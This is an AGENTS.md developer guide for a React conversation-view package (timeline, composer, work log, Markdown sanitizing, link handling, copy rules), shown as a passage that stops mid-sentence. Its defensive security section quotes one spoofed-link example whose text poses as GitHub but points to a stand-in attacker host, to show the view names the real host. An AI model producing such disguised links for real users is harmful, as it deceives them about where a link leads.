# AGENTS.md

This file guides coding agents working in `packages/conversation-ui`
(`@consola/conversation-ui`). `CLAUDE.md` imports it with `@AGENTS.md`, so
Claude Code reads it too. The repository's guide is the root `AGENTS.md`.
Paths below are relative to `packages/conversation-ui`.

## What it is

A conversation's view, in Consola's look: the timeline and the composer below
it. The timeline draws every item of a thread from the projection
`@consola/conversation-client` keeps, live or folded from a stored record; the
composer sends the person's messages and answers, as the client's commands,
through a runner the app hands in. Neither opens a connection of its own.
Consola's own item kinds are drawn there too. An MCP app is drawn in a frame
of its own ("MCP apps" below). Cloud-web and the desktop's renderer mount it.

t3 has no view package to fork (its web app has `ChatView`, its mobile app
`ThreadFeed`), so this is Consola's own code, AGPL (`package.json`; the root
`LICENSE`), checked by Biome and Oxlint like the rest of Consola's code. It
ports no file of t3's.

## Mounting it

```tsx
import {
  ConversationComposer,
  ConversationDropArea,
  ConversationTimeline,
} from '@consola/conversation-ui';
import '@consola/conversation-ui/styles.css';

<Theme>{/* Radix Themes, the app's own */}
  <ConversationDropArea className="app-pane">  {/* a column; files dropped on it attach */}
    <ConversationTimeline
      projection={state.stream.projection}  // ConversationState, from openLiveConversation
      status={state.thread ?? undefined}
      error={null}
      imageOrigins={['https://assets.sprocket.test']}  // default: none
      sandboxLinks={sandboxLinks}  // optional: Consola's sandbox link card ("Sandbox links")
      skills={menus.catalog.skills}  // optional: a person's `$skill` drawn as a chip
      hostMessages={presentHostMessage}  // optional: how the host's own messages read ("What it draws")
      itemSource={itemSource}  // optional: reads an opened row's output, change and images ("The work log")
      onOpenFileChange={showChange}  // optional: shows an edited file in the app's own view
      workspaceRoot={folder}  // optional: the session's folder, which paths are shortened against
      onOpenLink={openLink}  // optional: takes a click on a web link, true when it opened it ("Links say where they go")
      linkMenu={linkMenu}  // optional: a web link's menu, { openInApp?, openInSystem } ("Links say where they go")
      onOpenSubagent={openSubagent}  // optional: opens a subagent's own thread ("Subagents")
      providers={providers}  // optional: the host's providers, which name a subagent's model
      toolCallVisibility="showAll"  // optional: which steps are drawn
      signIn={signIn}                    // optional: the app's sign-in for a signed-out agent ("A failed run")
      onTryAgain={tryAgain}              // optional: sends a failed run's message again ("A failed run")
    />
    <ConversationComposer
      threadId={state.threadId}
      projection={state.stream.projection}
      phase={state.phase}               // 'ended' or 'stored': no composer, a line
      status={state.thread}
      runCommand={runCommand}           // below
      modelSelection={picked}           // optional: the app's model picker; else the thread's
      draft={draftOf(sessionId)}        // optional: the app holds it per session (below)
      onDraftChange={(update) => setDraftOf(sessionId, update)}
      allowAttachments                  // default false: only where the host stores uploads
      controls={<ModelPicker … />}      // optional: in the box's bottom row ("The model picker")
      menus={menus}                     // optional: the `/`, `$` and `@` menus ("The menus")
      usageLimit={limit}                // optional: the harness stopped on its limit ("The usage limit")
      checkout={checkout}               // optional: where it works, chosen before the first message ("The checkout strip")
      worktreeSetup={setup}             // optional: the worktree a first message waits on ("Worktree setup")
      autoFocus={personAskedForIt}      // default false
    />
  </ConversationDropArea>
</Theme>;
```

The runner is the app's: its services run each command through the
conversation, so a session that has ended sends nothing, and the composer shows
what refused it. The runtime provides what `conversation-client` asks of the
app, `SecureRandom` included.

```ts
import { composerCommand } from '@consola/conversation-client/operations';
import type { ComposerCommandRunner } from '@consola/conversation-ui';

const runCommand: ComposerCommandRunner = (command) =>
  runtime.runPromise(conversation.command(composerCommand(command)));
```

The draft (`ComposerDraft`: the box's text, the files attached, and the
message the host has not confirmed, as the command that was sent) is the
composer's own unless the app passes `draft`; `isEmptyDraft` says when an app
holding drafts may let one go. An app that unmounts the view while the session runs on (the
desktop does on every tab switch) holds it per session, so the text survives
and a message sent again after a lost confirmation keeps its ids.
`onDraftChange` is handed an updater (`DraftUpdate`), as React's `setState`
is: a send that settles after its view unmounted still calls it, and the
update applies to the draft the app holds then. Without `draft`, a remount
starts empty. An app that puts text into a draft it holds (the desktop pastes
a Fix, a code selection or a page's screenshot into a conversation's box)
changes it with `typed(text)`, the update the box makes as the person types,
so the last refusal is no longer said. While a message sent from the box is on
its way (`messageOnItsWay`: from the send until the host took or refused it),
the app keeps that text apart and adds it once the host has answered: the
host's confirmation empties the box only of the very text it sent, so text
added meanwhile would leave the sent message in the box, to be sent twice.

A half-filled answer to an agent's questions is the card's own too, unless the app passes
`questionDrafts` and `onQuestionDraftsChange` (`composer/questionDrafts.ts`). The app then keeps it
by the request that asked, for the last `QUESTION_DRAFTS_KEPT` requests. The composer drops one once
a thread that is caught up says its request waits for no answer.

The composer takes no `imageOrigins`: a question's text is drawn with the
image policy of the `ConversationViewContext` around it, which by default
loads no image. An app that allows images in questions too wraps the
composer in the same context the timeline makes.

- The app follows the thread (`conversation-client`'s `followThread`, or
  `applyThreadStreamItem` over a stored record) and hands the view each state.
  The view never touches a socket: cloud-web's `ui` mounts it, and that layer
  may not.
- It fills its parent's height and scrolls inside it, so the parent has a
  definite height. It reads Radix Themes' tokens from the page's `<Theme>`, so
  it takes the app's accent, radius and appearance, light or dark, with no
  setting of its own.
- The package ships source (`exports` point at `src/`): the app's bundler
  builds it, as it builds `conversation-client`. React, React DOM and Radix
  Themes are peers. The app's own typecheck then reads both packages' source,
  so its `tsconfig.json` needs `allowImportingTsExtensions` (with `noEmit`)
  and a `lib` of ES2022 or later (`Object.hasOwn`, `replaceAll`).
- The app's page should also set a content security policy with an `img-src`
  of the same origins, as a wall behind the view's own image policy (below).
- `ConversationViewContext` carries the image policy, the attachment
  preview, the app host, the sandbox links, the skills, how the host's
  messages read, the app's way to open links and its link menu to every
  row; `Markdown` and `TurnItemView` read it, so a view drawing them alone
  (a story, a test) provides it or gets the defaults.
- `ConversationDropArea` is the element the app lays the conversation out in
  (a column, `className` the app's own), so files dropped anywhere on it
  attach ("The composer", Attachments). A composer with no area around it
  takes a drop on its own card.
- The lightbox an attached image opens in is drawn at the page's root, on a
  layer whose `z-index` is `--cui-overlay-layer` (1000 when unset): an app
  with layers of its own sets it to its dialogs' (the desktop's `--z-modal`,
  above its in-app browser's pages).

## What it draws

`timeline/rows.ts` (`timelineRows`) turns the projection into rows: the host's
`visibleTurnItems`, in the order it committed them, one row per item, keyed
by the item's source thread and id. Left out, as t3 leaves them out: items of a
rolled-back run and a superseded stop's result (the wire's
`createOrchestrationV2TurnItemVisibility`), a message still waiting in the
queue, which the composer shows until its turn starts, and — when the embedding
app passes `hideUsageLimitNotice` because the composer's usage-limit strip is
showing — the latest run's usage-limit rows (`deriveUsageLimitNoticeRows` /
`withoutUsageLimitNoticeRows`: the limit error, Claude's pause notices and the
provider's own limit message), which return to history once another run starts,
and — when the app passes `hideWorktreeSetup` because the composer's worktree
setup card is showing — the line of a worktree being prepared for a run that
has not started, and that run's "Working for" and "Thinking" (`entries.ts`'
`hideWorktreeSetup`: nothing runs, and the card says what happens). Checkpoints
are drawn. What the list draws of the rows is
decided next, by `timeline/entries.ts` ("The work log" below).

`items/TurnItemView.tsx`'s `ITEM_VIEWS` has a view for each of the wire's 26
kinds, typed so a kind the wire gains fails the typecheck until it has one.
The views are grouped by what they are: `messages.tsx` (messages, thinking, a
proposed plan, a to-do list, a notification), `tools.tsx` (commands, file
changes, searches, a tool, a subagent, a checkpoint: each a line of the work
log, standing alone), `requests.tsx` (approvals, questions, secrets, links, reports: what was asked and how it
ended; answering is the composer's) and `notices.tsx` (a stop, a notice, an
error, a compaction, a handoff, a fork, a thread started). Each uses
`conversation-client`'s presentation helpers where one exists (a command's
display text, a tool call's lines, an item's output text, a compaction's
label, a question's answer).

- **A worktree being prepared** (the item the orchestration keeps on a first
  message's run while the host makes its worktree: a `command_execution` in
  its own words, though no command runs) draws as one quiet line with the
  worktree's mark, "Setting up a worktree", then "Set up a worktree" or why
  it did not (`items/worktreePreparation.ts`, `WorktreePreparationView`),
  never as a `$` command or a step of the work log (`timeline/nodes.ts`
  makes it a card), and is announced in the same words. It is told only
  by the id the orchestration gives it, the run's signal
  (`workspacePreparationTurnItemId`, which no harness's item can be named
  as), never by its words: an agent's command in the same words is drawn as a
  command, with its output.
- **An unknown kind** (a newer host's, or one of Consola's own before its
  view lands) draws as a plain row naming its kind and title
  (`UnknownItemView`), never as nothing.
- **An MCP app** (a `dynamic_tool` item whose output names one,
  `harness-core`'s `mcpAppFromToolItem`) draws in a sandboxed frame when the
  embedding app hands the view an `appHost` ("MCP apps" below); without one,
  or when the app cannot be drawn, its tool is a plain tool row.
- **Consola's sandbox link tool** (`consola_sandbox_link`) draws Consola's own
  card when the embedding app hands the view `sandboxLinks` ("Sandbox links"
  below); without it, a plain tool row.
- **An app's message** (a user message whose `context.app` names one) says it
  was sent by the app ("Sent by the <server> app", `data-sender="mcp-app"`),
  never as the person's own.
- **A host's message** (a user message whose id is one the host dispatched
  itself, `HOST_MESSAGE_PREFIX`: an agent run's prompt to its first agent, its
  reports of the agents that one dispatched, a person's follow-up it fenced)
  is never drawn as the person's own either: it says "Sent by Consola"
  (`HOST_SENDER`, `data-sender="host"`). The embedding app may say what it is
  instead (`hostMessages`, a `HostMessagePresenter`, `items/hostMessages.ts`):
  asked of each host's message, with whether it opens the thread (`first`, the
  first user message of the rows, so an agent run's prompt is told by where it
  is, never by its words), it answers a `sender` for over it, a `lead` drawn
  above it as plain text (never markup), and a `fold` whose label keeps the
  message's own text, closed. cloud-web introduces an agent run's prompt by
  what started it (the Slack message, the pull request) and folds Consola's
  instructions under "What the orchestrator was told"; the desktop hands none,
  and its machine host dispatches no such message.
- **A message's attachments** are drawn as the composer draws its own
  (`attachments/AttachmentStrip.tsx`), with no ×: an image the app has a
  preview of (`attachmentPreviewUrl`), or loads (`loadAttachmentImage`, its
  bytes as a PNG, JPEG, GIF or WebP `Blob`: `attachments/useLoadedImages.ts`),
  is a thumbnail that opens the lightbox over that message's images, with an
  empty square in its place while it loads, and anything else (a file, an
  image with no preview that did not load, or one whose preview the policy
  refuses) a tile with its name and size. The desktop loads them from the
  host (`attachments.read`); cloud-web does not yet.
- `testing/items.ts` holds one fixture of each kind (`ITEM_FIXTURES`, held to
  every kind by `satisfies`), which the tests and the dev page draw.

## The work log

An agent's steps (commands, edits, searches, tools, thoughts) are drawn as t3's
chat draws them: one line each, opened on a press. t3's wording is
`conversation-client`'s (`work-log/…`); the rules and the views are Consola's.

- **Entries** (`timeline/entries.ts`, `timelineEntries`, pure). The list draws
  entries, made from the rows in two steps: `nodes.ts` says what each row is (a
  message, a step, a subagent, a card), `conversation-client`'s
  `work-log/turnFolds` says what a finished turn hides. An entry is one of:
  - `item`: a message or a card, drawn by `TurnItemView`. `endsTurn` marks the
    last answer of a turn that is over.
  - `work`: the steps between two things said. Its finished steps are summed up
    in a heading ("Ran 3 commands"), and what the agent is on has a row each.
    Subagents started together are a `work` entry of their own, which
    `subagents/` draws ("Subagents" below).
  - `working` ("Working for 4m 12s"), `thinking`, `turn_fold` ("Worked for
    12m 40s") and `attempt_fold` ("Superseded attempt").
  - `mcp_sign_in_group`: two or more sign-in notices of one run, side by side.
- **Keys never change while a turn streams.** Steps keep the key of the first
  one whatever they are drawn as, and "Working for" and
  "Worked for" share a key, so nothing is drawn again from scratch.
- **Messages stay apart.** Every user message is an `item` entry under its row's
  key, never grouped or folded, and no other kind of entry has an `item`. The
  position markers rely on it (`entries.test.ts`).
- **What never joins a group**: a question or approval that waits, an answered
  question, an error, a notice, a sign-in, a notification, a to-do list, an MCP
  app, a sandbox link card, a worktree's preparation. Steps of another run or
  attempt do not join either.
  Once a run failed (but not on a usage limit, even while the composer's strip
  says it in the rows' place), its steps are drawn one by one.
- **What folds.** A turn that is over folds to its time and its last answer. A
  turn stays open while it runs or streams, when it failed, when it is the
  latest and was stopped, and when a record was cut off in it. A fold never
  hides what asks or warns, a running subagent, the latest compaction, a card
  that can still be answered, or the checkpoint's "4 files changed". A steer
  splits a turn: what came after it folds to "Continued for …". A checkpoint of
  no files is not drawn, and a stop's request goes once the turn stopped.
- **Live** is `status` being set and not `failed`. A stored record has no
  status, so nothing in it is under way.
- **A step and its approval are one line** (`timeline/nodes.ts`,
  `joinedRequests`). A request joins the step it is about when both name the
  same item of the harness's own (`nativeItemRef`: same driver and `nativeId`,
  both `strong`) in the same thread and a known run, never by their words.
  Claude's and Codex's do; an ACP agent's are `weak`, so its approvals keep a
  row of their own, as does one about a step with a card of its own. Once
  answered, a joined approval is no row (so a setting that hides its step hides
  it too), and the step carries it (`WorkStep.request`): allowed says "You
  approved this" in the opened step alone; refused makes the step `declined`,
  however its harness ended it, with "You declined this" and no output or exit
  code. Only a recorded decision this build knows counts (`answerOf`). Asked
  more than once, the last answer does. A group's summary leaves declined steps
  out and counts them apart ("· 1 declined").
- **A request that waits keeps its card**, never grouped or folded. A joined one
  that stands between steps is drawn after them, so they stay one entry and no
  key changes as it is asked and answered.
- **What the agent is doing** (`LiveStep.doing`, `log/present.ts`'s `stepDoing`
  for one row):
  - `running`: a ring in the icon's place, the label at full strength with the
    shimmer, and how long it has run at the right, always in sight, from two
    seconds on (`log/Elapsed.tsx`, which draws itself alone). A step that waited
    counts from the answer. With reduced motion the ring is whole, still and
    around a dot. A screen reader hears "Running:" before the label, never the
    time.
  - `waiting`: the harness records a command that waits for approval as
    `running`, so this is read from its request. A raised hand and "Waiting for
    your approval" (or "answer") in amber, with no motion and no time.
  - `thinking`: nothing runs or waits. "Thinking", with the ring and since when,
    and "· after Read src/clock.ts" where no row says the step before it.
  A command opened with no output says "Running for 1m 43s. No output yet."; with
  output it ends in "Running…". None of it shows in a stored record or an earlier
  turn. A thought has no mark: "Thinking" is a line of its own under it.
- **What the person presses opens where it is** (`log/drawn.ts`, pure: which
  lines a group draws, from what it drew before). It keeps its place, its left
  edge, its words and its element, and nothing else changes shape:
  - A group is one list of lines with one left edge, closed or open, live or
    over. A heading sums up its finished steps when there are two or more; its
    words are the same open, and only its arrow turns.
  - Closed, it draws the heading, the rows the person has open, the latest
    thought while the agent is there, and each step that runs or waits. With
    fewer than two finished steps it is its rows alone. Open, it draws the
    heading and every row in order, so a press only inserts or takes away the
    finished ones.
  - "Thinking" stands where the next step will. A step that ends joins the
    heading above as the next one starts, so from the second step on the line of
    what runs stands still.
  - Past four that run, the latest four are drawn under "+2 more running", which
    opens the others under itself. One that waits is never among them.
  - **While a row is open, no line above it comes, goes or folds**, whatever ends
    or starts, until the person closes it. So a heading that is needed then
    stands under it, summing up what comes after. A row stays when its step ends,
    its group settles and its turn ends. Closed, it folds into the heading once
    its step is over, and the keyboard goes there. A row the keyboard is on does
    not fold.
  - The finished rows under an open heading stand in a box that scrolls (below).
    What runs, waits or is thought stands outside it, as do rows that were open
    there before. A row never goes from one to the other while it is open or
    under the keyboard (`DrawnGroup.out`), and the box stays, closed, with the
    rows opened in it, so each stays the same element.
  What was drawn is kept in `LogState.drawn`, so a row that scrolled out and back
  is drawn on from there.
- **What was not done does not say that it was**: an edit or a search that runs,
  waits or was declined is "Edit <path>" and "Search …", in the past only once
  it is done (`work-log/entry`).
- **Labels** (`work-log/entry`, `workEntryLabel`): a command's own description
  when its title is one (`isCommandDescription`), else the command without its
  leading `cd … &&` and with short paths; a thought's first sentence; "Edited
  <path>" with its + and −; "Read <path>"; t3's words for the rest. The label is
  whole in the page and cut by CSS alone, so a screen reader hears all of it.
- **An opened row** (`log/StepBody.tsx`) reads through `itemSource`
  (`log/reads.ts`) and only while it is open. A command follows
  `commandOutput`, or reads its item once it ended when the app has none. An
  answer for a row that closed is dropped. What was read is kept in memory for
  the same item, so opening it again shows it at once, and an output that came
  to its end is not asked for again. What could not be read says why with "Try
  again", under the output that came before it failed. With no `itemSource` the
  row says `NOT_KEPT_WORDS`, and nothing says so while it is closed.
- **Output** keeps its terminal colours as styled spans, each `light-dark()` of
  t3's two palettes, so it follows the page with no setting. It follows its end
  while the person is there. A command and JSON go through
  `code/CodeTokens.tsx`.
- **Every word stands out 4.5 to 1**, in light and dark. A program's own colour
  that does not is moved towards black or white, and dimmed text is dimmed by
  its colour, never by opacity (`log/readable.ts`). `testing/contrast.ts`
  measures it from the colours the page computed.
- **A change** is drawn up to 4,000 lines, 200,000 characters and 2,000 a line
  (`cutDiff`), and says under it what is left out.
- **A box that scrolls fades** where it cuts something off (`log/cutEdges.ts`),
  but not under forced colours. The timeline keeps room for its scrollbar on
  both sides, so its column stays in line with the composer's.
- **Images** a step opened, or returned where its result is in the projection,
  stay under their entry: bytes from `itemSource.image` (PNG, JPEG, GIF or WebP
  only), drawn from `blob:` URLs the view makes and releases, opened in the
  lightbox. Each is read once while a row draws it (`log/imageStore.ts`), and the
  24 drawn last are kept after. A place is held while one loads; one that could
  not be read offers "Try again" there, and what is no image is left out. A
  tool's returned images that the projection left out show once its row
  is opened.
- **What is open** is kept per thread in the page's memory (`log/logState.ts`,
  the last 30 threads), so it survives scrolling and a pane drawn again. Every
  row is one element of one list (`log/WorkEntry.tsx`), whatever its group
  becomes, so an opened row keeps its elements, its scroll and the keyboard.
- **Opening stays put.** Opening or closing something stops the list following
  the end (`hold`), so what was pressed does not move; it follows again once the
  end is in sight. One exception: what opens below the view is brought into
  sight as far as it fits with its own line still in sight
  (`timeline/reveal.ts`), after the person's press alone, and for 1.5 s as its
  words come, unless they scroll. It makes room for what the press opened (of a
  heading, its `data-folds` rows), never for a row that comes later.
- **A turn that ends stays open around what the person opened in it** while it
  ran (`keptOpen`), until they fold it by its line. A row opened in a turn that
  was over keeps nothing open, and nothing outlasts the page.
- **An open heading's box** (`log/GroupRows.tsx`) scrolls past `min(18rem,
  50dvh)`, plus what its opened rows show, plus up to two rows rather than scroll
  for them, and fades where it cuts something off. It opens at its end while the
  agent is there, and follows new rows only while at its end. Up to 40 rows are
  all drawn; past that, the rows near what it shows, with the opened ones and the
  one the keyboard is on, each with its place in the list. Where a thought or a
  running step stands between finished rows, there is a box on each side.
- **A group says how many of its steps failed** after its summary, in red.
- **`toolCallVisibility`** is t3's: `showAll`, `hideSuccessful`, `hideAll`, and
  `zen`, which shows the answers alone. A hidden step is not announced.
- **Where it differs from t3**, on purpose: descriptions as labels, the
  checkpoint's line, notices and sign-ins kept in zen, a step that never ended
  still listed in its group, a group's failed steps counted on its line, a turn
  that ends with something open in it (t3 folds it all the same), an approval
  joined to its step (t3 draws both), waiting told apart from running, a row with
  its marks and its time for each step that runs (t3's closed group has one line
  for all, which names the last step between two, as if it still ran), what is
  pressed opening in place (t3's line turns into the group's heading), and what
  runs standing outside the group's box, always in sight.

## Code, messages and copying

How text is drawn, as t3's chat draws it, in Consola's look.

- **Code is coloured** by `code/CodeTokens.tsx`, `<CodeTokens code language />`: the code as text,
  for the caller's own `<pre>` or `<code>`. It is plain at once and coloured once its language has
  loaded; a language with no grammar, one that fails to load, and the end of a very long text
  stay plain. Only colour changes, so nothing moves.
  - **How.** `@shikijs/primitive`'s tokenizer over Shiki's JavaScript regex engine, with no `eval`
    and no WebAssembly, so each app's page policy stays as it is. It answers tokens, which become
    React elements, never an HTML string. The highlighter (`highlighter.ts`) and each language
    (`grammars.ts`) are chunks of their own, loaded on demand; only the names of the languages
    (`languages.ts`) and the small machine that drives them (`tokens.ts`) are in an app's first
    bundle. A new language is a line in each of the first two files and a sample in
    `tokens.test.ts`.
  - **Colours are CSS.** A token has a kind (`kinds.ts`) and the class `cui-code-<kind>`, whose
    colour is one of Radix Themes' scales, so light and dark follow the page's theme with nothing
    drawn again.
  - **A block that grows** (an answer streaming in) is carried on from its last whole line, and
    the lines drawn before stay the same objects. What was coloured is kept (300 blocks), so a row
    drawn again has its colours at once.
- **Hostile code cannot hold the page.** A JavaScript regex cannot be stopped half way, so each
  step is kept small. The clock is read after every line, and a block gives the page its turn
  after 6 ms. A line over 400 characters, or one that repeats a character over 100 times, is never
  read. A line over 250 ms (1 s for a language's first 20 lines, when its regexes are made), or
  5 s spent on one block in all, ends the block's colours; the time spent is kept with the block
  as it grows and is drawn again, and so is "gave up". After three such blocks the language stays
  plain. Fuzzing every grammar found two kinds of regex that take exponential time, in CSS and
  SCSS and in Go; `safeRegex` replaces them as a grammar loads. The slowest line it found after
  that takes about 100 ms. `tokens.test.ts` checks that no grammar keeps one, and reads hostile
  lines in every language: run it when Shiki's version moves.
- **A code block in Markdown** (`code/CodeBlock.tsx`) is a frame with its language, or the file its
  fence names, a wrap switch (on at first, as t3's) and a copy button. The fence's first line is
  read from the item's text at the block's place (`markdown/fence.ts`), so the allowlist lets
  nothing more through for it. A `<pre>` that holds more than one `<code>` is drawn as it is.
- **A hostile message cannot hold the page, or take the pane down.** A message over the budget is
  drawn as plain text, under a line that says so (`PlainText`), and copied as that text.
  - **The budget** (`markdown/limits.ts`, `MAX_…`). `withinLimits` reads the source once before it
    is parsed: 4,000 marks in all (a line of words is 0.25, emphasis, a bullet or a backtick 1, a
    bracket 0.5, a code block or a table 20), quotes and lists 40 deep on a line, 1,200 pipes and
    rows of tables, and three sums of squares (emphasis and brackets by paragraph, backticks by
    the paragraph's letters, long words). `limitTree` walks the parsed tree before its HTML is
    parsed: 100 deep, 800 tags, and a cost of 8,000 (nodes, tags and table cells, each with the
    formatting tags before it).
  - **Nothing can fool it.** Every line counts, code or not, whatever ends it (`\r` too), and
    nothing is ever taken off a count, so a fence or a closing tag the parser reads another way
    changes nothing. An answer with several hundred lines of code passes; far more is plain.
  - **What it costs at most.** Of some 2,800 fuzzed texts of up to 100,000 characters
    (`testing/markdownShapes.ts`, and random mixes of them), the slowest one took about 200 ms of
    CPU to parse, where 100,000 characters of plain prose take up to 175 ms. Before the limits one
    took 45 s. This is settled: widen it only for a text seen to be slow.
  - **A view that throws** leaves its item's plain text (`items/DrawBoundary.tsx`, in
    `TurnItemView` and in `Markdown`), and is tried again once the item changes.
- **What a copy holds.**
  - A code block's copy is the block's own text, exactly what is drawn, with no character left
    out. When it holds characters that do not show (harness-core's `shared/hiddenCharacters`, the
    one rule labels use too: control characters, zero-width ones, variation selectors, fillers,
    tags, marks that turn the text, half characters), the frame says
    "Holds hidden characters", and copying stays the person's choice. An emoji's own joiners, and
    a joiner between letters of a script written with them (Persian, Hindi), are ordinary.
  - A table's copy is its drawn rows and cells as a Markdown table (`markdown/tableText.ts`), from
    the cleaned tree, never the source.
  - A message's copy, whoever wrote it, and a plan's, is `messageCopyText` (`markdown/copyText.ts`)
    and nothing else. It is the Markdown as it was written, byte for byte, when the tree the view
    draws from holds plain Markdown alone: an allowlist of node types (prose, lists, quotes, code,
    tables, links). A fence says one word at most, its language; a block of code that cannot be
    confirmed to be that, or to be indented, is not plain. A link has words that show, a full web
    address and no title, or is an email whose words are its address. A table's rows have no more
    cells than it has columns. Anything else (raw HTML of any kind, a definition, a footnote, an
    image, a fence's title, a byte order mark) can hold text nobody sees, so the copy is the text
    the view draws. A file the person linked reads as its name first, and the text that makes is
    the one checked and copied. A text with
    characters that do not show is copied as the text that is drawn, without them; so is a
    table.
  - **Decided:** a full `http(s)` link's path and query are copied though they are not drawn. That
    is what copying a link is, its host is drawn beside it, and dropping addresses would make
    copying an answer useless.
- **The clipboard** is reached by `copy/useCopy.ts` alone, which only writes to it and never throws
  (the boundary test). `CopyAction` (`copy/IconAction.tsx`) is the button: its name stays the same,
  its icon and tooltip say "Copied" for 1.2 s, and a polite live region says it to a screen reader.
  `IconAction` is the small icon button, in the composer's style.
- **Messages** (`items/messages.tsx`, `items/messageParts.tsx`). A person's message is a bubble,
  folded with "Show more" once it is 352 px tall; the keyboard going to what the fold hides opens
  it. A line with its time and a copy button comes on hover or with the keyboard in the message
  (always on a touch screen), and takes no room, so nothing moves: a person's stands in the free
  space beside the bubble, an answer's in the 16px between rows (the row above a step gets those
  16px, 7 more than another would). It covers no text and no other row's button. A time says the
  clock today, the day too otherwise, and the whole date as its tooltip (`items/times.ts`).
- **Which answer has its line** is the list's to say: `TimelineEntryView` sets
  `ShowMessageMetaContext` to the entry's `endsTurn`, so only a turn's last answer has one. Drawn
  alone, every finished answer has one; `AssistantMessageView`'s `showMeta` wins over both. An
  answer that was stopped or failed says so either way, and one still being written has no line.
- **Plans, to-do lists and dividers.** A plan is a card with its first heading as its title
  (`items/plan.ts`), folded when long, with a copy button. What happens to the conversation (a
  compaction with its tokens, a handoff, a fork, a thread started, a stop) is a line across it
  (`items/Divider.tsx`). A notification and a to-do list are lines of the work log (`LogLine`): the
  first opens to its detail, the second has its steps under it, each with how long it took.
- **One of each, for rows and messages alike.** Icons are `log/icons.tsx`'s (`LogIcon`, whose
  colour is its place's), but for the composer's and the attachments' own. A time is `useSaidAt`
  (`items/times.ts`): the same words, with the same tooltip, at the end of a line and under a
  message. What folds shows its words, then one arrow that turns (`Disclosure`, `LogLine`, a
  turn's line, Markdown's `<details>`). A block of code, what an opened row shows and a program's
  text in a card share their frame and their type (the stylesheet's "One family").

## A failed run

`items/FailureView.tsx` draws an `error` item: what happened, one sentence of what to do, the
person's moves, and the provider's words and code folded under Details. Only the icon carries a
colour. A `system_notice` is a quiet line with the same icon column (`items/notices.tsx`).

- **Current or history.** `currentFailure` (`items/failure.ts`) is the error that ended the
  thread's latest executed run. The timeline puts it in the context, and only that row is drawn in
  full and offers a way on. Every other error is one muted line. A row drawn with no timeline
  around it counts as standing, with no moves.
- **Signed out** is `isProviderSignedOut`, the failure's code (`PROVIDER_SIGNED_OUT_CODE`, set by
  Claude's and Codex's harnesses), never its words. The app hands in `signIn`
  (`ConversationSignIn`: who, which profile, where the sign-in stands, start and cancel). Without
  it (cloud-web, where the person cannot sign the machine in) the row says the host's words and
  offers no sign-in.
- **Resend message** is the app's `onTryAgain(runId)`, which sends `resendCommand(projection, runId)`:
  the person's own message as a new one, null for a host's, an agent's or an app's message. It is
  offered where it may help (`mayTryAgain`), never for a usage limit. It names the message since
  "try again" beside Sign in reads as signing in again. While signed out, Sign in is the one move in
  sight; resending is under Details, for a person who signed in somewhere else.
- **Nothing is pressed for the person.** Signing in and sending again are two presses. A press
  within `PRESS_GUARD_MS` of a step's change counts for neither step, since the main button is one
  button whose words change.
- **State is the app's.** The list is virtualized, so the row keeps only what is in flight.
- **The keyboard** stays on the main button; a button that goes hands it to the next one, or to the
  list. A failure is an alert once; later steps are said politely.
- **Motion:** the padlock's shackle opens when the row sees the sign-in go through, and its keyhole
  breathes while the browser has it. Neither with reduced motion, and nothing else moves.
- The dev page draws every state: `?view=failures` (`dev/failures.tsx`).

## Every item is untrusted

An agent's text, a tool's output and a file's content can carry anything.

- **Text** an agent or a person wrote (messages, thinking, a plan, a
  subagent's task and answer, summaries, a question) is Markdown
  (`markdown/Markdown.tsx`): `react-markdown` with GitHub-flavoured Markdown
  (`remark-gfm`), raw HTML parsed (`rehype-raw`) and then cleaned with
  GitHub's allowlist (`rehype-sanitize`, whose `defaultSchema` is
  `hast-util-sanitize`'s), as t3 cleans a chat's (`shared/src/markdownHast.ts`,
  decided 2026-11-28). The schema (`markdown/sanitizeSchema.ts`) is t3's less
  t3's own link schemes and image protocols, with `title` dropped everywhere
  (an agent's hover text could pose as Consola's) and `<style>` stripped with
  its text. What survives is what agents write that Markdown cannot:
  `<details>`, `<br>`, `<kbd>`, `<sub>`/`<sup>`, `<picture>`, tables; scripts,
  styles, frames, forms, embeds and every event handler go, and an `<input>`
  stays only as a task list's disabled checkbox.
- **Program text** (a command and its output, a diff, a tool's input and
  output, search results) is drawn as text in a `<pre>`, which React escapes,
  cut at `MAX_TEXT_CHARS` with the rest counted. Code is coloured as text too
  ("Code, messages and copying").
- **The tree becomes React elements**, never an HTML string: no
  `dangerouslySetInnerHTML`, `innerHTML` or `srcdoc` anywhere (the boundary
  test refuses them).
- **Links say where they go.** A link is drawn only for an address written out
  in full (`https://…`, `webAddress`) or an email; it opens apart from the page
  (`target="_blank" rel="noopener noreferrer"`, which the boundary test checks
  on every element with a `target`), carries its address as its title, and
  names its host after its text unless the text, parsed as an address, is on
  that host (`markdown/linkHost.ts`: never a search of the text, so
  `[https://github.com/?evil.test](https://evil.test)` names `evil.test`). Any
  other link (relative, or one a page reads against its own address) is text.
- **The app may take a click on a web link** (`onOpenLink`, `links/linkClick.ts`),
  as t3's "Open links in" setting does: a message's link, a refused image's
  link and a search result's (`items/ExternalLink.tsx`), when its address is
  http or https (`webAddress`), never an email. It is asked with the address and
  the click's keys and button (`LinkClick`); answering true, it opened the link
  itself and the view stops the page's own opening (`preventDefault`); false
  leaves the link to open apart. The view reads no setting: the app decides
  what a plain click does, and a click with ⌘, Ctrl, Shift or Alt is its to
  send to the default browser. A middle-click fires no `click`, so it keeps the
  link's own way. Without `onOpenLink` (cloud-web) the links and their markup
  are as they were.
- **The app may give a web link a menu** (`linkMenu`, a `ConversationLinkMenu`,
  `links/linkMenu.tsx`), as t3's chat does (`externalLinkContextMenu.ts`): a
  message's link, a refused image's and a search result's, when its address is
  http or https, on a right-click, or on the menu key or Shift+F10 while
  the link has the keyboard (Chromium on a Mac turns neither key into a
  `contextmenu`, so the view sends its own, from the link's lower left
  corner). Its items, in t3's words and order: "Open in integrated browser"
  only where the app hands `openInApp`, "Open in system browser"
  (`openInSystem`) and "Copy Link", each with the address exactly as the link
  holds it, never parsed again. The copy goes through `copy/useCopy.ts` and a
  polite live region beside the link says "Link copied" or "Could not copy the
  link"; opening is the app's, which reports its own failures. Choosing an item
  closes the menu, and the keyboard goes back to the link, as Escape gives it
  back. It is Radix Themes' `ContextMenu`, drawn in a portal: it carries the
  root class itself (`.consola-conversation.cui-link-menu`) and stands on the
  lightbox's layer (`--cui-overlay-layer`, which Radix's popper takes from the
  content's `z-index`), and React's events from it end there, so a folded
  message under it does not open as the keyboard reaches an item. The view
  reads no setting: the person chose where. An email has no menu, and without
  `linkMenu` (cloud-web) no link has one and the markup is as it was.
- **Fragments never reach the address.** The desktop's renderer routes on the
